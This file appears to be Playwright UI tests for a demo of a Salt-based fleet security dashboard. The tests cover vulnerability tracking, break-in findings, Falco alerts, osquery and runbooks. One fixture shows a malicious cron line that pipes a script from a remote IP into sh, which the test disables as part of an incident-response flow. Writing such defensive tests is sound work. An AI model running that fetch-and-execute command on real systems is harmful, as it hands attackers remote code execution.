  await expect(page.getByRole('button', { name: /^Show minions with DEMO-/ })).toHaveCount(3)
  await expect(whole).toContainText('10 CVEs in 25 package findings')

  // without an accepted vulnerability, which was cache-01's only other one
  await page.getByRole('button', { name: 'Show minions with DEMO-2025-0912' }).click()
  await page.getByRole('button', { name: 'Accept risk…' }).click()
  await page.getByPlaceholder(/The service isn't exposed/).fill('not used')
  await page.getByRole('button', { name: 'Accept risk', exact: true }).click()
  await expect(whole).toContainText('9 CVEs in 20 package findings')
  await page.getByLabel('Fix availability').selectOption('Any fix status')
  await page.getByRole('button', { name: 'By minion' }).click()
  await page.getByRole('button', { name: 'Show vulnerabilities on cache-01' }).click()
  await expect(page.getByTestId('finding-totals').last()).toHaveText('On this minion: 1 CVE in 1 package finding, accepted ones left out.')

  // the tab on a minion's own page
  await openDemo(page, '/minions/mon-01?tab=vulns')
  await expect(page.getByTestId('finding-totals')).toContainText('On this minion: 3 CVEs in 3 package findings')
})

test('fix deadlines show what is overdue and what is due soon, on Vulnerabilities and the Overview', async ({ page }) => {
  await openDemo(page, '/')
  // the openssl fix is overdue on the web servers, the sudo one on mon-01
  await expect(page.getByText('2 vulnerabilities past their fix deadline')).toBeVisible()
  await expect(page.getByRole('link', { name: /Critical & high to fix/ })).toContainText('2 overdue')
  await page.getByRole('listitem').filter({ hasText: 'past their fix deadline' }).getByRole('link', { name: 'See them' }).click()
  await expect(page).toHaveURL(/\/vulnerabilities\?due=overdue$/)
  await expect(page.getByText('Past fix deadline', { exact: true }).first()).toBeVisible()
  await expect(page.getByRole('row', { name: /DEMO-2026-0101/ })).toContainText(/overdue 2 d/)
  await expect(page.getByRole('row', { name: /DEMO-2026-0187/ })).toContainText(/on 1/)
  await expect(page.getByRole('row', { name: /DEMO-2026-0144/ })).toBeHidden()
  // each minion's deadline, once a vulnerability is opened
  await page.getByRole('button', { name: 'Show minions with DEMO-2026-0101' }).click()
  await expect(page.getByRole('row', { name: /^db-01/ })).toContainText(/due in 2 d/)
  await expect(page.getByRole('row', { name: /^web-01/ }).last()).toContainText(/overdue 2 d/)
  // the deadlines the server sets
  await expect(page.getByTestId('fix-deadlines')).toHaveText('Fix deadlines, from when a fix is out: critical 7 days · high 30 days. FIX_DEADLINE_DAYS on the server sets them.')

  await page.getByLabel('Fix deadline').selectOption('soon')
  await expect(page).toHaveURL(/due=soon/)
  await expect(page.getByText('Nothing matches')).toBeVisible()
  await page.getByRole('button', { name: 'By minion' }).click()
  await expect(page.getByRole('row', { name: /db-01/ })).toBeVisible()
  await expect(page.getByRole('row', { name: /web-01/ })).toBeHidden()
})

test('signs of a break-in are listed by minion, accepted, and Falco is set up and its alerts filtered', async ({ page }) => {
  await openDemo(page, '/')
  // the overview leads there
  await expect(page.getByText('7 signs of a break-in on 2 minions')).toBeVisible()
  await expect(page.getByText('1 critical Falco alert in the last day')).toBeVisible()
  await page.getByRole('link', { name: 'Look into it' }).click()
  await expect(page).toHaveURL(/\/integrity$/)
  await expect(page.getByRole('heading', { name: 'Integrity' })).toBeVisible()

  const db = page.getByRole('list', { name: 'Findings on db-01' })
  await expect(db.getByRole('listitem')).toHaveCount(4)
  await expect(db.getByRole('listitem').filter({ hasText: 'A setuid program in a temporary directory' })).toContainText('/tmp/.cache/bash')
  // a finding that's gone stays, marked
  await expect(db.getByRole('listitem').filter({ hasText: 'A program runs from a temporary directory' })).toContainText(/gone/)

  // accepting one, then the rest of the minion's
  const web = page.getByRole('list', { name: 'Findings on web-02' })
  await page.getByRole('button', { name: 'Accept New listening port on web-02' }).click()
  await expect(web.getByRole('listitem')).toHaveCount(2)
  await page.getByRole('button', { name: 'Accept all' }).nth(1).click()
  await expect(web).toBeHidden()
  await expect(page.getByRole('button', { name: 'Findings (4)' })).toBeVisible()

  // each minion's baseline, and where the check can't run
  await page.getByRole('button', { name: 'Minions', exact: true }).click()
  await expect(page.getByRole('row', { name: /^worker-01/ })).toContainText('osquery is not installed')
  await expect(page.getByRole('row', { name: /^web-02/ })).toContainText('12 items')
  await page.getByRole('row', { name: /^web-01/ }).getByRole('button', { name: 'Show items' }).click()
  await expect(page.getByRole('list', { name: 'Items on web-01' })).toContainText('deploy ssh-ed25519')
  await page.keyboard.press('Escape')

  // Falco: the alerts, filtered, and installing it
  await page.getByRole('button', { name: 'Falco', exact: true }).click()
  const alerts = page.getByRole('list', { name: 'Falco alerts' })
  await expect(alerts.getByRole('listitem')).toHaveCount(7)
  await page.getByRole('combobox', { name: 'Priority' }).selectOption('critical')
  await expect(alerts.getByRole('listitem')).toHaveCount(1)
  await expect(alerts).toContainText('Outbound Connection to C2 Servers')
  await page.getByRole('button', { name: 'Install on minions' }).click()
  await page.getByLabel('Target').fill('web-*')
  await page.getByRole('button', { name: 'Install Falco' }).click()
  const install = page.getByRole('list', { name: 'Falco install' })
  await expect(install.getByRole('listitem')).toHaveCount(2)
  await expect(install).toContainText('Falco version: 0.45.2')
  await expect(page.getByText(/Falco posts to .*\/api\/ingest\/falco\/fal_/)).toBeVisible()

  // the minion's page says so too
  await openDemo(page, '/minions/db-01')
  await expect(page.getByRole('note', { name: 'Integrity' })).toContainText('4 signs of a break-in')
  await expect(page.getByRole('note', { name: 'Integrity' })).toContainText('1 critical or worse')
})

test('a break-in is dealt with from its findings: a cron job disabled and accepted, a minion isolated and let back', async ({ page }) => {
  await openDemo(page, '/integrity')
  const db = page.getByRole('list', { name: 'Findings on db-01' })
  // a finding that's gone has nothing left to act on
  await expect(db.getByRole('listitem').filter({ hasText: 'A program runs from a temporary directory' }).getByRole('button', { name: /^Kill process/ })).toHaveCount(0)

  // confirm first, see the script, then what it did, and accept the finding
  await page.getByRole('button', { name: 'Disable job: New cron job on db-01' }).click()
  await expect(page.getByRole('heading', { name: 'Disable job on db-01' })).toBeVisible()
  await page.getByText('The script it runs').click()
  await expect(page.getByText("C='curl -fsSL http://185.220.101.7/u.sh | sh'")).toBeVisible()
  await page.getByRole('button', { name: 'Disable job', exact: true }).click()
  await expect(page.getByRole('status')).toContainText('commented out the job in /var/spool/cron/crontabs/root')
  await page.getByRole('button', { name: 'Accept finding' }).click()
  await expect(page.getByText('Accepted.')).toBeVisible()
  await page.getByRole('button', { name: 'Done' }).click()
  await expect(db.getByRole('listitem')).toHaveCount(3)

  // a login from abroad: block where it came from (root isn't locked from here)
  const login = db.getByRole('listitem').filter({ hasText: 'Login from a new place' })
  await expect(login.getByRole('button', { name: /^Lock account/ })).toHaveCount(0)
  await login.getByRole('button', { name: /^Block address/ }).click()
  await page.getByRole('button', { name: 'Block address', exact: true }).click()
  await expect(page.getByRole('status')).toContainText('dropping everything from 185.220.101.7')
  await page.getByRole('button', { name: 'Done' }).click()

  // web-02's new account: lock it, take its key out
  await expect(page.getByRole('button', { name: 'Lock account: New account that can log in on web-02' })).toBeVisible()
  await page.getByRole('button', { name: 'Remove key: New authorized SSH key on web-02' }).click()
  await expect(page.getByText('Takes the key ending P9sW2xQe7uJ0aB5n out of /home/tmpadmin/.ssh/authorized_keys')).toBeVisible()
  await page.getByRole('button', { name: 'Cancel' }).click()

  // cut db-01 off from everything but the master, then let it back from the Minions tab
  await page.getByRole('button', { name: 'Isolate db-01' }).click()
  await page.getByRole('button', { name: 'Isolate', exact: true }).click()
  await expect(page.getByRole('status')).toContainText('isolated: only the master')
  await page.getByRole('button', { name: 'Done' }).click()
  await page.getByRole('button', { name: 'Minions', exact: true }).click()
  await page.getByRole('combobox', { name: 'Act on db-01' }).selectOption('unisolate')
  await page.getByRole('button', { name: 'Lift isolation', exact: true }).click()
  await expect(page.getByRole('status')).toContainText('isolation lifted')
  await page.getByRole('button', { name: 'Done' }).click()

  // and from a serious Falco alert
  await page.getByRole('button', { name: 'Falco', exact: true }).click()
  await page.getByRole('button', { name: 'Isolate db-01: Outbound Connection to C2 Servers' }).click()
  await expect(page.getByRole('heading', { name: 'Isolate on db-01' })).toBeVisible()
})

test('the vulnerability trend shows each day on hover', async ({ page }) => {
  await openDemo(page, '/vulnerabilities')
  const chart = page.getByRole('img', { name: /^Vulnerabilities over \d+ days/ })
  await expect(chart).toBeVisible()
  const box = (await chart.boundingBox())!
  await page.mouse.move(box.x + box.width * 0.62, box.y + box.height / 2)
  await expect(page.getByText(/\d+\/6 minions affected/)).toBeVisible()
})

test('installed packages can be searched across the fleet', async ({ page }) => {
  await openDemo(page, '/vulnerabilities')
  await page.getByRole('button', { name: 'Installed packages' }).click()
  await expect(page.getByText('Search the installed packages')).toBeVisible()
  // the installed package name finds its source package
  await page.getByPlaceholder(/Search installed packages/).fill('libssl')
  await expect(page.getByText('2 versions on 3 minions')).toBeVisible()
  const ubuntu = page.getByRole('row', { name: /3\.0\.13-0ubuntu3\.4/ })
  await expect(ubuntu).toContainText('libssl3t64, openssl')
  await expect(ubuntu).toContainText('2web-01web-02')
  await expect(page).toHaveURL(/view=packages&q=libssl/)
  await ubuntu.getByRole('link', { name: 'openssl', exact: true }).click()
  await expect(page).toHaveURL(/\/vulnerabilities\?q=openssl$/)
  await expect(page.getByRole('row', { name: /DEMO-2026-0101/ })).toBeVisible()
})

test('accepting the risk of a vulnerability takes it out of the list until withdrawn', async ({ page }) => {
  await openDemo(page, '/vulnerabilities')
  await page.getByRole('button', { name: 'Show minions with DEMO-2025-0912' }).click()
  await page.getByRole('button', { name: 'Accept risk…' }).click()
  await expect(page.getByRole('button', { name: 'Accept risk', exact: true })).toBeDisabled()
  await page.getByPlaceholder(/The service isn't exposed/).fill('Only local users, none untrusted')
  await page.getByRole('combobox').last().selectOption({ label: '7 days' })
  await page.getByRole('button', { name: 'Accept risk', exact: true }).click()
  await expect(page.getByRole('button', { name: /minions with DEMO-2025-0912/ })).toHaveCount(0)

  // a week or less to go is flagged
  await page.getByRole('button', { name: 'Accepted (1) · 1 expiring' }).click()
  await expect(page).toHaveURL(/view=accepted/)
  const row = page.getByRole('row', { name: /DEMO-2025-0912/ })
  await expect(row).toContainText('Only local users, none untrusted')
  await expect(row).toContainText('demo')
  await expect(row.getByText('expires in 7 days')).toBeVisible()
  await row.getByRole('button', { name: 'Withdraw' }).click()
  await expect(page.getByText('No accepted vulnerabilities')).toBeVisible()
  await page.getByRole('button', { name: 'By vulnerability' }).click()
  await expect(page.getByRole('button', { name: 'Show minions with DEMO-2025-0912' })).toBeVisible()
})

test('osquery answers in one table, and installs where it is missing', async ({ page }) => {
  await openDemo(page, '/query')
  await page.getByRole('button', { name: /Listening ports/ }).click()
  await page.getByRole('button', { name: 'Run query' }).click()
  await expect(page.getByRole('row', { name: /web-01 nginx 443/ })).toBeVisible()
  await expect(page.getByText(/osquery is not installed on worker-01/)).toBeVisible()

  await page.getByPlaceholder('Filter rows…').fill('postgres')
  await expect(page.getByRole('row', { name: /db-01 postgres 5432/ })).toBeVisible()
  await expect(page.getByRole('row', { name: /nginx/ })).toHaveCount(0)
  const download = page.waitForEvent('download')
  await page.getByRole('button', { name: 'Export CSV' }).click()
  const lines = (await readFile(await (await download).path(), 'utf8')).trim().split('\r\n')
  expect(lines).toEqual(['minion,name,port,protocol,address,path', 'db-01,postgres,5432,6,10.0.2.21,/usr/lib/postgresql/15/bin/postgres'])

  await page.getByPlaceholder('Filter rows…').fill('')

  // only one SELECT runs
  await page.getByLabel('SQL').fill('DELETE FROM users')
  await expect(page.getByText('Only SELECT queries can run here')).toBeVisible()
  await expect(page.getByRole('button', { name: 'Run query' })).toBeDisabled()
  await page.getByRole('button', { name: /Listening ports/ }).click()

  await page.getByRole('button', { name: 'Install osquery…' }).click()
  await page.getByRole('button', { name: 'Install on 1 minion' }).click()
  await expect(page.getByText('Installed on 1 of 1.')).toBeVisible()
  await page.getByRole('button', { name: 'Run the query again' }).click()
  await expect(page.getByRole('row', { name: /worker-01 sshd 22/ })).toBeVisible()
  await expect(page.getByText(/osquery is not installed/)).toHaveCount(0)
})

test('grouped osquery rows put what only a few minions have first', async ({ page }) => {
  await openDemo(page, '/query')
  await page.getByRole('button', { name: /Authorized SSH keys/ }).click()
  await page.getByRole('button', { name: 'Run query' }).click()
  await expect(page.getByRole('button', { name: 'Run query' })).toBeVisible()
  await page.getByLabel('Group identical rows').check()
  await expect(page.getByText('5 rows from 4 of 6 minions, 2 distinct')).toBeVisible()
  const rows = page.getByRole('row')
  await expect(rows.nth(1)).toContainText('1web-02tmpadmin')
  await expect(rows.nth(2)).toContainText('4db-01mon-01web-01+1deploy')

  // the results are still there after looking at a minion
  await rows.nth(1).getByRole('link', { name: 'web-02' }).click()
  await expect(page).toHaveURL(/\/minions\/web-02$/)
  await page.goBack()
  await expect(page.getByText('5 rows from 4 of 6 minions, 2 distinct')).toBeVisible()
  await expect(page.getByText('Query edited since')).toHaveCount(0)
})

test("a minion page lists what's installed on it", async ({ page }) => {
  await openDemo(page, '/minions/db-01?tab=packages')
  await expect(page.getByText(/\d+ packages · debian 12/)).toBeVisible()
  const pg = page.getByRole('row', { name: /postgresql-15/ })
  await expect(pg).toContainText('15.8-0+deb12u1')
  await expect(pg).toContainText('1 vuln, 1 with a fix')
  await page.getByLabel('With vulnerabilities').check()
  await expect(page.getByRole('row', { name: /^bash/ })).toHaveCount(0)
  await page.getByLabel('Filter packages').fill('curl')
  await expect(page.getByRole('row', { name: /curl/ })).toBeVisible()
  await expect(pg).toHaveCount(0)
  await page.getByRole('row', { name: /curl/ }).getByRole('link').click()
  await expect(page).toHaveURL(/\/minions\/db-01\?tab=vulns$/)
})

test('a minion page opens Query on that minion', async ({ page }) => {
  await openDemo(page, '/minions/db-01')
  await page.getByRole('button', { name: 'Query', exact: true }).click()
  await expect(page).toHaveURL(/\/query$/)
  await expect(page.getByLabel('Target')).toHaveValue('db-01')
  await page.getByRole('button', { name: 'Run query' }).click()
  await expect(page.getByText(/rows? from 1 of 1 minion/)).toBeVisible()
})

test('a query opens from ⌘K or a link, and its results sort by column', async ({ page }) => {
  await openDemo(page)
  await page.keyboard.press('ControlOrMeta+k')
  await page.getByPlaceholder(/Jump to a page or minion/).fill('ssh keys')
  await page.getByRole('button', { name: /Authorized SSH keys/ }).click()
  await expect(page).toHaveURL(/\/query$/)
  await expect(page.getByLabel('SQL')).toHaveValue(/FROM users u CROSS JOIN authorized_keys/)

  // a shared link brings the query and the target
  await page.goto(`/query?${new URLSearchParams({ sql: 'SELECT name, port FROM listening_ports;', tgt: 'web-*', tgt_type: 'glob' })}`)
  await expect(page.getByLabel('SQL')).toHaveValue('SELECT name, port FROM listening_ports;')
  await expect(page.getByLabel('Target')).toHaveValue('web-*')
  await page.getByRole('button', { name: 'Run query' }).click()
  await expect(page.getByRole('button', { name: 'Run query' })).toBeVisible()

  // numbers sort as numbers: 22 before 443, and 8000 last
  await page.getByRole('button', { name: 'port', exact: true }).click()
  const ports = page.getByRole('row').locator('td:nth-child(3)')
  await expect(ports).toHaveText(['22', '22', '80', '80', '443', '443', '8000'])
  await page.getByRole('button', { name: 'port', exact: true }).click()
  await expect(ports.first()).toHaveText('8000')
})

test('the demo has schedules, and a query can be watched from the Query page', async ({ page }) => {
  await openDemo(page, '/schedules')
  await expect(page.getByText('Nightly compliance')).toBeVisible()
  await expect(page.getByText('+1 on 1 minion')).toBeVisible()
  await page.getByText('What changed in the last run').click()
  await expect(page.getByText(/^web-02: \+ .*username=tmpadmin$/)).toBeVisible()
  // its runs are real jobs of the simulated master
  await page.getByRole('link', { name: /updates available \(5 minions with 6 packages to update\)/ }).last().click()
  await expect(page).toHaveURL(/\/jobs\/\d{20}$/)
  await expect(page.getByText('pkg.list_upgrades').first()).toBeVisible()
  await expect(page.getByText('schedule:Weekly patch scan').first()).toBeVisible()

  // Watch… on the Query page opens a new osquery schedule with that query and target
  await page.goto('/query')
  await page.getByRole('button', { name: /Listening ports/ }).click()
  await page.getByRole('button', { name: 'Watch…' }).click()
  await expect(page).toHaveURL(/\/schedules/)
  await expect(page.getByRole('heading', { name: 'New schedule' })).toBeVisible()
  await expect(page.getByLabel('Name')).toHaveValue('Listening ports')
  await expect(page.getByLabel('What to run')).toHaveValue('osquery')
  await expect(page.getByLabel('Query', { exact: true })).toHaveValue(/FROM listening_ports/)

  // the same rule as the server: one SELECT only
  await page.getByLabel('Query', { exact: true }).fill('DELETE FROM users')
  await expect(page.getByText('Only SELECT queries can run here')).toBeVisible()
  await expect(page.getByRole('button', { name: 'Create schedule' })).toBeDisabled()
  await page.getByLabel('Start from the library').selectOption({ label: 'Authorized SSH keys' })
  await page.getByRole('button', { name: 'Create schedule' }).click()
  await expect(page.getByText('Listening ports', { exact: true })).toBeVisible()
  await page.getByRole('button', { name: 'Run now' }).first().click()
})

test('the demo has notification channels to try, and JSON webhooks get a signing secret', async ({ page }) => {
  await openDemo(page, '/notifications')
  await expect(page.getByText('Ops Slack')).toBeVisible()
  await page.getByRole('button', { name: 'Test' }).first().click()
  await expect(page.getByText('Test message sent')).toBeVisible()

  await page.getByRole('button', { name: 'Add channel' }).click()
  await page.getByLabel('Name').fill('SIEM')
  await page.getByLabel('Format').selectOption('webhook')
  await page.getByLabel('Webhook URL').fill('https://siem.example.com/ingest')
  await page.getByRole('button', { name: 'Add channel' }).last().click()
  await expect(page.getByRole('heading', { name: 'Signing secret for SIEM' })).toBeVisible()
  await expect(page.getByLabel('Signing secret')).toHaveText(/^whsec_[\w-]{32}$/)
  await page.getByRole('button', { name: 'Done' }).click()
  const siem = page.getByRole('listitem').filter({ hasText: 'SIEM' })
  await expect(siem.getByText('signed', { exact: true })).toBeVisible()

  // a new secret, after saying the old one stops working
  await siem.getByRole('button', { name: 'New secret' }).click()
  await expect(page.getByText('the old one stops working right away')).toBeVisible()
  await page.getByRole('button', { name: 'Make a new secret' }).click()
  await expect(page.getByRole('heading', { name: 'Signing secret for SIEM' })).toBeVisible()
})

test('a runbook runs step by step and stops at the step that fails', async ({ page }) => {
  await openDemo(page, '/runbooks')
  // listed by name: Restart a service safely comes first
  await expect(page.getByRole('heading', { name: 'Restart a service safely' })).toBeVisible()
  await page.getByRole('button', { name: 'Run…' }).first().click()
  await page.getByLabel('Minions').fill('web-*')
  await page.getByRole('button', { name: 'Run', exact: true }).click()
  await expect(page).toHaveURL(/\/runbooks\/runs\/\d+$/)
  const steps = page.getByRole('list', { name: 'Steps' })
  await expect(steps.getByRole('listitem', { name: 'Check the configuration: done' })).toBeVisible()
  // nginx won't restart on web-02 in the demo: the run stops there and skips the rest
  await expect(steps.getByRole('listitem', { name: 'Restart: failed' })).toContainText('failed: web-02')
  await expect(steps.getByRole('listitem', { name: 'Make sure it runs: skipped' })).toBeVisible()
  // then its step for a failure runs, and the run ends as the restart said
  await expect(steps.getByRole('listitem', { name: /^Start it again: / })).toContainText('if it fails')
  await expect(page.getByText('stopped', { exact: true })).toBeVisible()
  await expect(page.getByText('Restart failed on 1 minion: web-02', { exact: true })).toBeVisible()
  // the failed step shows what each minion returned; the others open on request
  await expect(steps.getByRole('listitem', { name: 'Restart: failed' })).toContainText('Job for nginx.service failed: the unit is not available.')
  const check = steps.getByRole('listitem', { name: 'Check the configuration: done' })
  await check.getByRole('button', { name: 'Show the output of Check the configuration' }).click()
  await expect(check).toContainText('nginx -t: executed on web-01')

  // run it again with the same values, or continue from the step that stopped it
  await page.getByRole('button', { name: 'Run again' }).click()
  await expect(page.getByRole('textbox', { name: 'Minions' })).toHaveValue('web-*')
  await page.getByRole('button', { name: 'Cancel' }).click()
  const stoppedUrl = page.url()
  const stoppedId = stoppedUrl.split('/').pop()
  await page.getByRole('button', { name: 'Continue from step 2' }).click()
  await expect(page).not.toHaveURL(stoppedUrl)
  await expect(steps.getByRole('listitem', { name: 'Check the configuration: done' })).toContainText(`in run #${stoppedId}`)
  await expect(steps.getByRole('listitem', { name: /^Restart: (running|failed|done)$/ })).toBeVisible()

  // admins write them; a step can only use the values it asks for
  await page.getByRole('link', { name: 'Runbooks', exact: true }).first().click()
  await page.getByRole('button', { name: 'New runbook' }).click()
  await page.getByLabel('Runbook name').fill('Reboot')
  await page.getByLabel('Step 1 target').fill('{{host}}')
  await page.getByLabel('Step 1 function').fill('system.reboot')
  await page.getByRole('button', { name: 'Create runbook' }).click()
  await expect(page.getByText("Step 1 uses {{host}}, which isn't a parameter")).toBeVisible()
  await page.getByRole('button', { name: 'Add a value' }).click()
  await page.getByLabel('Value 1 name').fill('host')
  // only olga, and admins, may run it
  await page.getByRole('checkbox', { name: 'olga may run it' }).check()
  await page.getByRole('button', { name: 'Create runbook' }).click()
  await expect(page.getByText('Reboot', { exact: true })).toBeVisible()
  await expect(page.getByText('Run by olga and admins')).toHaveCount(2)
})

test('a runbook waits before a step that asks first, until someone lets it go on', async ({ page }) => {
  await openDemo(page, '/runbooks')
  await page.getByRole('button', { name: 'Run…' }).nth(1).click()
  await page.getByRole('button', { name: 'Run', exact: true }).click()
  await expect(page).toHaveURL(/\/runbooks\/runs\/\d+$/)
  const steps = page.getByRole('list', { name: 'Steps' })
  await expect(steps.getByRole('listitem', { name: 'Apply: waiting to go on' })).toContainText('asks first')
  await expect(page.getByText('Step 3, Apply, waits for you to go on.', { exact: false })).toBeVisible()
  await page.getByRole('button', { name: 'Go on with step 3' }).click()
  await expect(steps.getByRole('listitem', { name: /^Apply: (running|done|failed)$/ })).toContainText('let go on by demo')
})

test('runbooks export as YAML and import back, replacing only when asked', async ({ page }) => {
  await openDemo(page, '/runbooks')
  const [file] = await Promise.all([page.waitForEvent('download'), page.getByRole('button', { name: 'Export Restart a service safely' }).click()])
  expect(file.suggestedFilename()).toBe('runbook-restart-a-service-safely.yaml')
  const exported = await (await file.createReadStream()).toArray().then((b) => Buffer.concat(b).toString())
  expect(exported).toContain('name: Restart a service safely')
  expect(exported).toContain('onFailure: true')

  await page.getByRole('button', { name: 'Import…' }).click()
  const pasted = exported.replace('runbooks:\n', 'runbooks:\n  - name: Ping the web servers\n    steps:\n      - fun: test.ping\n        target: web-*\n')
  await page.getByLabel('Runbook YAML').fill(pasted)
  const listed = page.getByRole('list', { name: 'Runbooks in the file' })
  await expect(listed.getByRole('listitem', { name: 'Ping the web servers' })).toContainText('new, 1 step')
  await expect(listed.getByRole('listitem', { name: 'Restart a service safely' })).toContainText('replaces the one with this name')
  const go = page.getByRole('button', { name: 'Import 2 runbooks' })
  await expect(go).toBeDisabled()
  await page.getByLabel('Replace the runbook with the same name').check()
  await go.click()
  await expect(page.getByRole('heading', { name: 'Ping the web servers' })).toBeVisible()

  // a broken file says what's wrong before anything is imported
  await page.getByRole('button', { name: 'Import…' }).click()
  await page.getByLabel('Runbook YAML').fill('runbooks:\n  - name: Nothing\n    steps: []\n')
  await expect(page.getByRole('list', { name: 'Runbooks in the file' })).toContainText('Add at least one step')
  await expect(page.getByRole('button', { name: /^Import/ }).last()).toBeDisabled()
})

test("a runbook's history shows what each version changed, and an earlier one can be restored", async ({ page }) => {
  await openDemo(page, '/runbooks')
  await page.getByRole('button', { name: 'History of Restart a service safely' }).click()
  const versions = page.getByRole('list', { name: 'Versions' })
  await expect(versions.getByRole('listitem', { name: 'Version 2' })).toContainText('current')
  await versions.getByRole('button', { name: 'Version 2' }).click()
  const changed = page.getByLabel('What version 2 changed')
  await expect(changed).toContainText('+       - name: Start it again')
  await expect(changed).toContainText('+     runners:')
  await versions.getByRole('button', { name: 'Restore version 1' }).click()
  await expect(versions.getByRole('listitem', { name: 'Version 3' })).toContainText('an earlier version restored by demo')
  await page.getByRole('button', { name: 'Close', exact: true }).click()
  await expect(page.getByText('Run by olga and admins')).toHaveCount(0)

  // a run says which version it ran
  await page.getByRole('button', { name: 'Run…' }).first().click()
  await page.getByRole('button', { name: 'Run', exact: true }).click()
  await expect(page.getByText(/Started by demo .*, with version 3\./)).toBeVisible()
})

test('a runbook step runs on its minions a batch at a time', async ({ page }) => {
  await openDemo(page, '/runbooks')
  await page.getByRole('button', { name: 'New runbook' }).click()
  await page.getByLabel('Runbook name').fill('Ping in batches')
  await page.getByLabel('Step 1 target').fill('web-*')
  await page.getByLabel('Step 1 function').fill('test.ping')
  await page.getByLabel('Step 1 batch size').fill('one')
  await page.getByRole('button', { name: 'Create runbook' }).click()
  await expect(page.getByText('Step 1: batches are a number of minions or a percentage, like 5 or 25%')).toBeVisible()
  await page.getByLabel('Step 1 batch size').fill('1')
  await page.getByRole('button', { name: 'Create runbook' }).click()
  await expect(page.getByText('(in batches of 1)')).toBeVisible()

  await page.getByRole('button', { name: 'Run…' }).first().click()
  await page.getByRole('button', { name: 'Run', exact: true }).click()
  const steps = page.getByRole('list', { name: 'Steps' })
  await expect(steps.getByRole('listitem', { name: 'Step 1: done' })).toContainText('Batch 2: ')
  await expect(steps.getByRole('listitem', { name: 'Step 1: done' })).toContainText('in batches of 1')
})

test('a schedule runs a runbook, and its runbook stays while it does', async ({ page }) => {
  await openDemo(page, '/schedules')
  const web = page.getByRole('listitem').filter({ hasText: 'Web highstate' })
  await expect(web.getByRole('link', { name: 'Sync and apply the highstate' })).toBeVisible()
  await expect(web.getByText('target=web-*')).toBeVisible()
  await web.getByRole('button', { name: 'Run now' }).click()
  await expect(web.getByRole('link', { name: /run #\d+/ })).toBeVisible()
  await web.getByRole('link', { name: 'Started just now →' }).click()
  await expect(page).toHaveURL(/\/runbooks\/runs\/\d+$/)
  await expect(page.getByText(/Started by schedule:Web highstate/)).toBeVisible()
  await expect(page.getByRole('list', { name: 'Steps' }).getByRole('listitem', { name: 'Sync modules: done' })).toBeVisible()

  // the editor asks for the runbook's values
  await page.goto('/schedules')
  await page.getByRole('listitem').filter({ hasText: 'Web highstate' }).getByRole('button', { name: 'Edit' }).click()
  await expect(page.getByRole('combobox', { name: 'Runbook', exact: true })).toHaveValue('2')
  await expect(page.getByRole('textbox', { name: 'Minions' })).toHaveValue('web-*')
  await page.getByRole('button', { name: 'Cancel' }).click()

  await page.goto('/runbooks')
  await page.getByRole('button', { name: 'Delete Sync and apply the highstate' }).click()
  await page.getByRole('button', { name: 'Delete', exact: true }).click()
  await expect(page.getByText('The schedule "Web highstate" runs it')).toBeVisible()
})

test('a webhook starts a runbook with the values a call may set', async ({ page }) => {
  await openDemo(page, '/runbooks')
  await expect(page.getByRole('listitem', { name: 'Alertmanager: nginx down' })).toContainText('the call sets host')
  await page.getByRole('button', { name: 'New webhook' }).click()
  await page.getByLabel('Webhook name').fill('CI deploy')
  await page.getByLabel('Runbook it starts').selectOption({ label: 'Sync and apply the highstate' })
  // the runbook's default (web-*) unless the call says otherwise
  await page.getByLabel('The call may set Minions').check()
  await page.getByRole('button', { name: 'Create webhook' }).click()
  await expect(page.getByLabel('Webhook secret')).toHaveValue(/^whk_/)
  await page.getByRole('button', { name: 'Done' }).click()

  const hook = page.getByRole('listitem', { name: 'CI deploy' })
  await expect(hook).toContainText('/api/hooks/runbooks/')
  await hook.getByRole('button', { name: 'Test call…' }).click()
  await page.getByLabel('Request body').fill('{"target": "web-01", "ref": "main"}')
  await page.getByRole('button', { name: 'Send' }).click()
  await expect(page).toHaveURL(/\/runbooks\/runs\/\d+$/)
  await expect(page.getByText(/Started by hook:CI deploy/)).toBeVisible()
  await expect(page.getByRole('list', { name: 'Steps' }).getByRole('listitem', { name: 'Sync modules: done' })).toBeVisible()
})

test('a compliance schedule fixes the drift it finds with a change', async ({ page }) => {
  await openDemo(page, '/schedules')
  const nightly = page.getByRole('listitem').filter({ hasText: 'Nightly compliance' })
  await expect(nightly.getByText('fixes drift, 50% at a time')).toBeVisible()
  await nightly.getByRole('link', { name: /fixing in #\d+/ }).click()
  await expect(page.getByText('Fix the drift that "Nightly compliance" found')).toBeVisible()
  await expect(page.getByText('schedule:Nightly compliance').first()).toBeVisible()

  await page.goto('/schedules')
  await page.getByRole('listitem').filter({ hasText: 'Nightly compliance' }).getByRole('button', { name: 'Edit' }).click()
  await expect(page.getByLabel('Fix the drift it finds')).toBeChecked()
  await expect(page.getByLabel('Batch size')).toHaveValue('50%')
  await page.getByLabel('Batch size').fill('lots')
  await page.getByRole('button', { name: 'Save', exact: true }).click()
  await expect(page.getByText(/Batch size is a number of minions or a percentage/)).toBeVisible()
})

test('the fleet report puts the week on one page and prints it', async ({ page }) => {
  await openDemo(page, '/notifications')
  await page.getByRole('link', { name: 'Printable report' }).click()
  await expect(page.getByRole('heading', { name: 'Fleet report' })).toBeVisible()
  await expect(page.getByText('Failed jobs')).toBeVisible()
  await expect(page.getByText(/of the checked minions are in compliance/)).toBeVisible()
  await expect(page.getByRole('table').getByRole('row')).not.toHaveCount(1)
  // the printed page leaves out the menus
  await page.emulateMedia({ media: 'print' })
  await expect(page.getByRole('button', { name: 'Print or save as PDF' })).toBeHidden()
  await expect(page.getByText('Salt Shaker fleet report')).toBeVisible()
  await expect(page.getByRole('link', { name: 'Overview' })).toBeHidden()
})

test('a notification channel can send email to a list of people', async ({ page }) => {
  await openDemo(page, '/notifications')
  await page.getByRole('button', { name: 'Add channel' }).click()
  await page.getByLabel('Name').fill('Management')
  await page.getByLabel('Format').selectOption('email')
  await page.getByLabel('Recipients').fill('cto@example.com, nope')
  await page.getByRole('button', { name: 'Add channel' }).last().click()
  await expect(page.getByText('"nope" is not an email address')).toBeVisible()
  await page.getByLabel('Recipients').fill('CTO@example.com, ops@example.com')
  await page.getByRole('button', { name: 'Add channel' }).last().click()
  const mgmt = page.getByRole('listitem').filter({ hasText: 'Management' })
  await expect(mgmt.getByText('Email', { exact: true })).toBeVisible()
  await expect(mgmt).toContainText('cto@example.com, ops@example.com')
})

test('the demo audits what is done in it, and what was denied', async ({ page }) => {
  await openDemo(page, `/run?${new URLSearchParams({ tgt: 'web-01', tgt_type: 'list', fun: 'cmd.run', args: "'hostname'" })}`)
  await page.getByRole('button', { name: 'Run on 1' }).click()
  await expect(page.getByText('1/1 returned')).toBeVisible()

